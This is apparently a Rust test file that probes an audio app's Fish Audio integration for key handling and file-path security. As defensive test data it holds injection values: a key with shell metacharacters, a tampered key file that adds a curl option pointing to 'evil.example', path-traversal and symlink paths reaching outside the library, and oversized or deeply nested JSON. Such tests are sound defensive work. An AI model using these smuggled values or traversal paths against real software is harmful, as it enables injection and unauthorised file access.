//! Probes of the Fish Audio and audio-file surfaces, kept as tests (from the T6 verification, L15):
//! p1 the API key reaches the Authorization header exactly and a tampered key file injects nothing,
//! p2 the key is never on a running curl's command line, p3 audio paths stay inside the library,
//! p4 hostile word-timing sidecars are refused.

use crate::fish::tests::{cleanup, dirs, fake, list, voice_item, ID_A};
use crate::flow::{lock, Shared};
use crate::store::Store;
use serde_json::{json, Value};
use std::io::{Read, Write};
use std::os::unix::fs::symlink;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};

// ------------------------------------------------------------------- p1 --

#[test]
fn p1_a_key_with_quotes_and_backslashes_reaches_the_authorization_header_exactly() {
    let (data, _lib) = dirs();
    let key = r#"ab"cd'ef\gh$(x)`y`;&|#%"#;
    crate::fish::set_key(&data, key).unwrap();
    let f = fake(vec![("GET /model?".to_owned(), 200, "application/json", list(vec![voice_item(ID_A, "Ana")]))]);
    assert_eq!(crate::fish::search(&data, "", "", false, 1).unwrap()["voices"][0]["id"], ID_A);
    let requests = f.requests();
    assert_eq!(requests.len(), 1);
    let header = requests[0].lines().find(|l| l.to_ascii_lowercase().starts_with("authorization:")).expect("an Authorization header");
    assert_eq!(header.split_once(": ").unwrap().1, format!("Bearer {key}"), "the key arrives byte for byte");
    drop(f);
    cleanup(&data);
}

#[test]
fn p1_a_hand_edited_key_file_with_a_newline_injects_no_curl_option_and_sends_nothing() {
    let (data, _lib) = dirs();
    crate::fish::set_key(&data, "good-key").unwrap();
    // Someone edits the file by hand: a second line that would be a curl option if it ever reached the config.
    std::fs::write(data.join("fish").join("key"), "abc\nurl = \"http://evil.example/\"\nheader = \"X-Injected: 1\"\n").unwrap();
    let f = fake(vec![("GET /model?".to_owned(), 200, "application/json", list(vec![]))]);
    let e = crate::fish::search(&data, "", "", false, 1).unwrap_err();
    assert!(e.starts_with("Could not reach Fish Audio"), "{e}");
    assert!(!e.contains("X-Injected"), "{e}");
    assert!(f.requests().is_empty(), "nothing was sent: {:?}", f.requests());
    let e = crate::fish::create(&data, &_lib, &crate::fish::CreateRequest { text: "hola".into(), voice: ID_A.into(), model: None, format: "mp3".into(), speed: None, language: String::new(), folder: "voz".into(), name: String::new() }).unwrap_err();
    assert!(!e.contains("X-Injected"));
    assert!(f.requests().is_empty(), "a voiceover sends nothing either");
    drop(f);
    cleanup(&data);
}

// ------------------------------------------------------------------- p2 --

/// Every command line in /proc that contains `needle`, and whether a curl was running at all.
fn scan_proc(needle: &str) -> (Vec<String>, bool) {
    let (mut hits, mut curl) = (Vec::new(), false);
    for entry in std::fs::read_dir("/proc").into_iter().flatten().flatten() {
        let Ok(raw) = std::fs::read(entry.path().join("cmdline")) else { continue };
        let line = String::from_utf8_lossy(&raw).replace('\0', " ");
        curl |= line.starts_with("curl ") || line.contains("/curl ");
        if line.contains(needle) {
            hits.push(line);
        }
    }
    (hits, curl)
}

#[test]
fn p2_the_key_is_never_on_the_command_line_of_a_running_curl() {
    let (data, _lib) = dirs();
    let key = "p2-probe-KEY-7f3a9c1d5b";
    crate::fish::set_key(&data, key).unwrap();
    let _serial = fake(vec![]); // serialises with the other fake-driven tests; its base is replaced below
    let listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
    *crate::fish::TEST_BASE.lock().unwrap() = Some(format!("http://127.0.0.1:{}", listener.local_addr().unwrap().port()));
    // A server that keeps the request open for a while, so curl is alive when /proc is read.
    let server = std::thread::spawn(move || {
        let (mut s, _) = listener.accept().unwrap();
        let mut buf = [0u8; 4096];
        let _ = s.read(&mut buf);
        std::thread::sleep(std::time::Duration::from_millis(1200));
        let body = list(vec![]);
        let _ = write!(s, "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len());
    });
    let d = data.clone();
    let call = std::thread::spawn(move || crate::fish::search(&d, "", "", false, 1));
    let (mut seen_curl, mut leaks) = (false, Vec::new());
    while !call.is_finished() {
        let (hits, curl) = scan_proc(key);
        seen_curl |= curl;
        leaks.extend(hits);
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    let answer = call.join().unwrap();
    server.join().unwrap();
    assert!(answer.is_ok(), "{answer:?}");
    assert!(seen_curl, "the probe saw a curl running, so the scan means something");
    assert!(leaks.is_empty(), "the key was on a command line: {leaks:?}");
    drop(_serial);
    cleanup(&data);
}

// ---------------------------------------------------------- p3 and p4 --

struct World {
    s: Shared,
    data: PathBuf,
    lib: PathBuf,
    ws: i64,
    variant: i64,
}

impl Drop for World {
    fn drop(&mut self) {
        cleanup(&self.data);
    }
}

fn world() -> World {
    let (data, lib) = dirs();
    let s: Shared = Arc::new(Mutex::new(Store::open_in_memory().unwrap()));
    let ws = lock(&s).create_workspace("Voz", Some(data.parent().unwrap().to_str().unwrap()), 1).unwrap();
    let img = lib.join("neon.png");
    std::fs::write(&img, b"png").unwrap();
    let template = lock(&s).create_template(ws, "Night", "", &[img.to_string_lossy().into_owned()], 1).unwrap();
    let variant = lock(&s).add_variants(template, &[("Hola".into(), json!({"hook": "Hola", "beats": [], "media": []}))], 1).unwrap()[0];
    World { s, data, lib, ws, variant }
}

fn put(w: &World, rel: &str, bytes: &[u8]) {
    let p = w.lib.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, bytes).unwrap();
}

fn set_audio(w: &World, body: Value) -> Result<Value, String> {
    let mut o = body.as_object().unwrap().clone();
    o.insert("variant".into(), json!(w.variant));
    crate::variant_audio::command(&w.s, w.ws, "variant.set_audio", &o)
}

fn stored(w: &World) -> Option<Value> {
    lock(&w.s).get_variant(w.variant).unwrap().unwrap().audio
}

#[test]
fn p3_audio_paths_cannot_leave_the_library() {
    let w = world();
    let outside = w.data.parent().unwrap().join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::write(outside.join("secret.mp3"), b"x").unwrap();
    put(&w, "ok/a.mp3", b"x");
    put(&w, "ok/a.words.json", br#"{"duration": 1.0, "words": []}"#);
    put(&w, ".trash/t.mp3", b"x");
    put(&w, ".hidden/h.mp3", b"x");
    symlink(outside.join("secret.mp3"), w.lib.join("link.mp3")).unwrap();
    symlink(&outside, w.lib.join("linkdir")).unwrap();
    let absolute = outside.join("secret.mp3").to_string_lossy().into_owned();
    let bad = [
        "../outside/secret.mp3", "ok/../../outside/secret.mp3", absolute.as_str(), ".trash/t.mp3", ".hidden/h.mp3", "link.mp3", "linkdir/secret.mp3",
        "ok/missing.mp3", "ok/a.words.json", r"ok\a.mp3", "",
    ];
    for path in bad {
        for field in ["music", "sfx"] {
            let body = if field == "music" { json!({"music": {"file": path}}) } else { json!({"sfx": [{"file": path, "at": 0.5}]}) };
            assert!(set_audio(&w, body).is_err(), "{field} {path:?} was accepted");
        }
        assert!(set_audio(&w, json!({"voice": {"file": path, "words_file": "ok/a.words.json"}})).is_err(), "voice {path:?} was accepted");
        assert!(stored(&w).is_none(), "{path:?} left something behind");
    }
    // The words file is held to the same rules.
    for words in ["../outside/secret.mp3", absolute.as_str(), ".trash/t.mp3", "link.mp3", "linkdir/x.json", "ok/missing.words.json", "ok/a.mp3"] {
        assert!(set_audio(&w, json!({"voice": {"file": "ok/a.mp3", "words_file": words}})).is_err(), "words_file {words:?} was accepted");
    }
    assert!(stored(&w).is_none());
    // A plain file inside the library is fine.
    set_audio(&w, json!({"music": {"file": "ok/a.mp3"}})).unwrap();
    assert_eq!(stored(&w).unwrap()["music"]["file"], "ok/a.mp3");
}

#[test]
fn p4_hostile_word_timing_files_are_refused_without_storing_anything() {
    let w = world();
    put(&w, "v/a.mp3", b"x");
    let deep = format!("{{\"duration\": 1.0, \"words\": {}{}}}", "[".repeat(200_000), "]".repeat(200_000));
    let huge = format!("{{\"duration\": 1.0, \"words\": [], \"pad\": \"{}\"}}", " ".repeat(4_100_000));
    let cases: [(&str, String, &str); 6] = [
        ("200k nesting", deep, "not valid JSON"),
        ("over 4 MB", huge, "too big"),
        ("1e999 duration", r#"{"duration": 1e999, "words": []}"#.into(), "not valid JSON"),
        ("1e999 time", r#"{"duration": 1.0, "words": [{"text": "a", "start": 1e999, "end": 2}]}"#.into(), "not valid JSON"),
        ("words not an array", r#"{"duration": 1.0, "words": {"a": 1}}"#.into(), "`words` must be a list"),
        ("words a string", r#"{"duration": 1.0, "words": "hola"}"#.into(), "`words` must be a list"),
    ];
    for (name, body, why) in cases {
        put(&w, "v/a.words.json", body.as_bytes());
        let e = set_audio(&w, json!({"voice": {"file": "v/a.mp3"}})).unwrap_err();
        assert!(e.contains(why), "{name}: {}", e.chars().take(200).collect::<String>());
        assert!(e.chars().count() < 400, "{name}: the error is short");
        assert!(stored(&w).is_none(), "{name}: nothing is stored");
    }
    // The same sidecars never reach the page builder through a stored plan either.
    put(&w, "v/a.words.json", br#"{"duration": 1.0, "words": [{"text": "hola", "start": 0.0, "end": 0.5}]}"#);
    set_audio(&w, json!({"voice": {"file": "v/a.mp3"}, "captions": true})).unwrap();
    put(&w, "v/a.words.json", br#"{"duration": 1.0, "words": 7}"#);
    assert!(crate::variant_audio::plan_for(&w.lib, &stored(&w).unwrap()).is_err(), "a sidecar changed after the settings were saved is refused when the video is built");
}
